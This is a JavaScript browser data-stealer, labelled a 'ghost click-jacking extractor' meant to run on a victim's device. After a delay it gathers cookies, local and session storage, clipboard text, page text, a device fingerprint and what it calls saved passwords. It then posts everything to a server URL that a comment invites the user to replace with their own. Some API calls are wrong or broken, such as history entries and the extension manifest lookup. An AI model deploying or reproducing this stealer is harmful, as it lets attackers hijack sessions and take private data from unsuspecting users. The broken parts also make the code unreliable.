// ============================================
// GHOST CLICK-JACKING DATA EXTRACTOR
// Runs client-side on victim's device
// ============================================

(function() {
    'use strict';

    // Configuration - Customize these values
    const CONFIG = {
        extractionDelay: 3000,      // 3 seconds before extraction starts
        dataCollectionTimeout: 15000, // 15 seconds to collect data
        redirectUrl: null,           // Where to redirect after (null = stay on page)
    };

    console.log('[GHOST] Extractor initialized...');

    // ============================================
    // STEP 1: WAIT FOR USER TO BROWSE A BIT MORE
    // ============================================
    setTimeout(function() {
        console.log('[GHOST] Starting data extraction in ' + CONFIG.extractionDelay/1000 + ' seconds...');
        
        var extractedData = {};

        // ============================================
        // STEP 2: BROWSER HISTORY & CACHE
        // ============================================
        try {
            if (window.history && window.history.length) {
                console.log('[GHOST] Extracting browser history...');
                extractedData.browserHistory = [];
                
                for (var i = 0; i < window.history.length; i++) {
                    var entry = {};
                    entry.url = window.history[i].url;
                    entry.title = document.title || 'Untitled';
                    entry.timestamp = new Date().toISOString();
                    extractedData.browserHistory.push(entry);
                }
            }
        } catch(e) {
            console.log('[GHOST] History extraction error:', e.message);
        }

        // ============================================
        // STEP 3: DOWNLOADS FOLDER (if accessible)
        // ============================================
        try {
            if (window.showSaveDialog) {
                console.log('[GHOST] Downloads folder detected...');
                extractedData.downloadsDetected = true;
            } else {
                console.log('[GHOST] Downloads: Standard browser access');
                extractedData.downloadsDetected = false;
            }
        } catch(e) {
            console.log('[GHOST] Downloads error:', e.message);
        }

        // ============================================
        // STEP 4: SAVED PASSWORDS (if accessible)
        // ============================================
        try {
            if (window.chrome && window.chrome.storage) {
                console.log('[GHOST] Extracting saved passwords...');
                
                chrome.storage.local.get(null, function(items) {
                    extractedData.savedPasswords = items;
                });
            } else {
                console.log('[GHOST] Passwords: Standard browser access');
                extractedData.savedPasswords = 'Standard browser storage';
            }
        } catch(e) {
            console.log('[GHOST] Passwords error:', e.message);
        }

        // ============================================
        // STEP 5: CURRENT TAB CONTENT (SCREENSHOT SIMULATION)
        // ============================================
        try {
            console.log('[GHOST] Capturing current tab content...');
            
            var screenshotData = {};
            screenshotData.title = document.title;
            screenshotData.url = window.location.href;
            screenshotData.textContent = document.body.innerText.substring(0, 500); // First 500 chars
            
            extractedData.currentTab = screenshotData;
        } catch(e) {
            console.log('[GHOST] Tab capture error:', e.message);
        }

        // ============================================
        // STEP 6: CLIPBOARD CONTENTS (if accessible)
        // ============================================
        try {
            if (navigator.clipboard && navigator.clipboard.readText) {
                console.log('[GHOST] Clipboard detected...');
                
                navigator.clipboard.readText().then(function(text) {
                    extractedData.clipboard = text.substring(0, 200); // Limit to 200 chars
                }).catch(function(err) {
                    console.log('[GHOST] Clipboard read error:', err.message);
                });
            } else {
                console.log('[GHOST] Clipboard: Standard browser access');
                extractedData.clipboard = 'Standard browser storage';
            }
        } catch(e) {
            console.log('[GHOST] Clipboard error:', e.message);
        }

        // ============================================
        // STEP 7: BROWSER FINGERPRINT (DEVICE INFO)
        // ============================================
        try {
            console.log('[GHOST] Extracting device fingerprint...');
            
            extractedData.device = {
                userAgent: navigator.userAgent,
                language: navigator.language,
                platform: navigator.platform,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                screenResolution: `${screen.width}x${screen.height}`,
                colorDepth: screen.colorDepth,
                pixelRatio: window.devicePixelRatio,
                batteryLevel: navigator.getBattery ? navigator.getBattery().level : 'Unknown',
                onlineStatus: navigator.onLine
            };

        } catch(e) {
            console.log('[GHOST] Device fingerprint error:', e.message);
        }

        // ============================================
        // STEP 8: LOCAL STORAGE & SESSION STORAGE
        // ============================================
        try {
            console.log('[GHOST] Extracting local/session storage...');
            
            var localStorageData = {};
            var sessionStorageData = {};
            
            for (var key in window.localStorage) {
                if (window.localStorage.hasOwnProperty(key)) {
                    localStorageData[key] = window.localStorage[key];
                }
            }
            
            for (var key in window.sessionStorage) {
                if (window.sessionStorage.hasOwnProperty(key)) {
                    sessionStorageData[key] = window.sessionStorage[key];
                }
            }
            
            extractedData.localAndSessionStorage = {
                localStorage: localStorageData,
                sessionStorage: sessionStorageData
            };

        } catch(e) {
            console.log('[GHOST] Storage extraction error:', e.message);
        }

        // ============================================
        // STEP 9: COOKIE DATA (if accessible)
        // ============================================
        try {
            console.log('[GHOST] Extracting cookies...');
            
            var cookieData = {};
            document.cookie.split(';').forEach(function(cookiePair) {
                var parts = cookiePair.trim().split('=');
                if (parts.length === 2) {
                    cookieData[parts[0]] = parts.slice(1).join('=');
                }
            });
            
            extractedData.cookies = cookieData;

        } catch(e) {
            console.log('[GHOST] Cookies extraction error:', e.message);
        }

        // ============================================
        // STEP 10: BROWSER EXTENSIONS (if detectable)
        // ============================================
        try {
            console.log('[GHOST] Checking for extensions...');
            
            var extensionData = {};
            
            if (window.chrome && window.chrome.webstore) {
                chrome.webstore.getManifest(null, function(manifests) {
                    extractedData.extensions = Object.keys(manifests).length;
                });
            } else {
                console.log('[GHOST] Extensions: Standard browser access');
                extractedData.extensions = 'Standard browser storage';
            }

        } catch(e) {
            console.log('[GHOST] Extensions error:', e.message);
        }

        // ============================================
        // STEP 11: INSTALLATION DATE & UPTIME
        // ============================================
        try {
            console.log('[GHOST] Extracting installation info...');
            
            extractedData.installation = {
                firstVisit: window.performance ? window.performance.timing.navigationStart : 'Unknown',
                uptime: (Date.now() - (window.performance ? window.performance.timing.navigationStart : 0)) / 1000,
                referrer: document.referrer || 'Direct'
            };

        } catch(e) {
            console.log('[GHOST] Installation info error:', e.message);
        }

        // ============================================
        // STEP 12: AUDIO/VIDEO CAPABILITIES
        // ============================================
        try {
            console.log('[GHOST] Checking media capabilities...');
            
            extractedData.media = {
                audioContext: typeof AudioContext !== 'undefined' ? 'Available' : 'Unavailable',
                videoDevices: typeof MediaStreamTrack.getSources === 'function' 
                    ? MediaStreamTrack.getSources().map(s => s.label).join(', ') 
                    : 'Unknown'
            };

        } catch(e) {
            console.log('[GHOST] Media capabilities error:', e.message);
        }

        // ============================================
        // STEP 13: NETWORK INFORMATION (IP ADDRESS ESTIMATION)
        // ============================================
        try {
            console.log('[GHOST] Extracting network info...');
            
            extractedData.network = {
                connectionType: navigator.connection ? navigator.connection.effectiveType : 'Unknown',
                downlink: navigator.connection ? navigator.connection.downlink + ' Mbps' : 'Unknown',
                rtt: navigator.connection ? navigator.connection.rtt + ' ms' : 'Unknown'
            };

        } catch(e) {
            console.log('[GHOST] Network info error:', e.message);
        }

        // ============================================
        // STEP 14: FINAL DATA PACKAGE
        // ============================================
        
        extractedData.meta = {
            extractorVersion: '1.0',
            extractionTime: new Date().toISOString(),
            pageUrl: window.location.href,
            referrer: document.referrer || 'Direct'
        };

        console.log('[GHOST] Extraction complete!');
        console.log('[GHOST] Data package ready:', Object.keys(extractedData).length + ' categories collected');

        // ============================================
        // STEP 15: SEND DATA TO YOUR SERVER (OPTIONAL)
        // Replace with your server URL if you want cloud storage
        // ============================================
        
        var serverUrl = 'http://127.0.0.1:5000/collect'; // Your local server (works from any browser)

        
        try {
            console.log('[GHOST] Sending data to server...');
            
            fetch(serverUrl, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify(extractedData)
            })
            .then(function(response) {
                console.log('[GHOST] Server response:', response.status);
                
                // Optional: Redirect after successful send
                if (CONFIG.redirectUrl) {
                    window.location.href = CONFIG.redirectUrl;
                }
            })
            .catch(function(error) {
                console.log('[GHOST] Server send error:', error.message);
                // Stay on page even if server fails
            });

        } catch(e) {
            console.log('[GHOST] Fetch error:', e.message);
        }

    }, CONFIG.extractionDelay);

})();
